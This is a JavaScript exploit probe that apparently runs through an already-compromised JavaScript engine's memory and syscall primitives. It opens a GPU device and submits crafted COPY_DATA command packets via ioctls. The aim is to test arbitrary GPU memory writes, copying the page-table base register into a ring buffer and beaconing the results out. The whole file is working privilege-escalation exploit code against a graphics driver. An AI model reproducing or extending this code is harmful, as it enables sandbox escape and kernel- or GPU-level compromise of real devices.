// probe324 — memory write via COPY_DATA register->memory, the exact direction
// amdgpu itself emits (gfx_v9_0_copy_data: src=register, dst_sel=5, confirm).
// Source register 0x28eb = vmid0 PT base = 0x64de0005 (known, readable).
// Destination = ring[0] at 0xf800044000 (proven mapped, currently 0xc0023f00).
//   ctrl = src_sel0 | dst_sel(5)<<8 | WR_CONFIRM = 0x00100500
//   after=0x64de0005 -> memory write path works for COPY_DATA
//   after=0xc0023f00 -> the memory write path is blocked for this IB too
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const VA_LO = 0x00044000, VA_HI = 0x000000f8; // 0xf800044000 ring[0]
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let before = 0, wfr = -2, f1 = -2, closer = -2, fr1 = -2, after = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyread() {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002); // TC/L2 -> reg
  write32(F + 0x10, VA_LO);
  write32(F + 0x14, VA_HI);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function copywrite() {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100500); // src_sel=0 reg, dst_sel=5 memory, confirm
  write32(F + 0x10, 0x000028eb); // src register = vmid0 PT base
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, VA_LO);      // dst address low
  write32(F + 0x1c, VA_HI);      // forced dst_hi: (0xf8 & 0xfffff)|0x01000000,
                                 // low 16 bits preserved -> VA stays 0xf800044000
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    copyread();
    return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy0' },
            { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read0' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  copywrite();
  const calls = [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyw' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }];
  copyread();
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy1' });
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read1' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { before = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  wfr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  f1 = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
  closer = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
  fr1 = v[4] === null ? -2 : Number(BigInt.asIntN(64, v[4]));
  after = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P324', `fd=${fd}|before=${h(before)}|copyw=${wfr}|flush=${f1}|close=${closer}|copy1=${fr1}|after=${h(after)}|e${e}`);
}
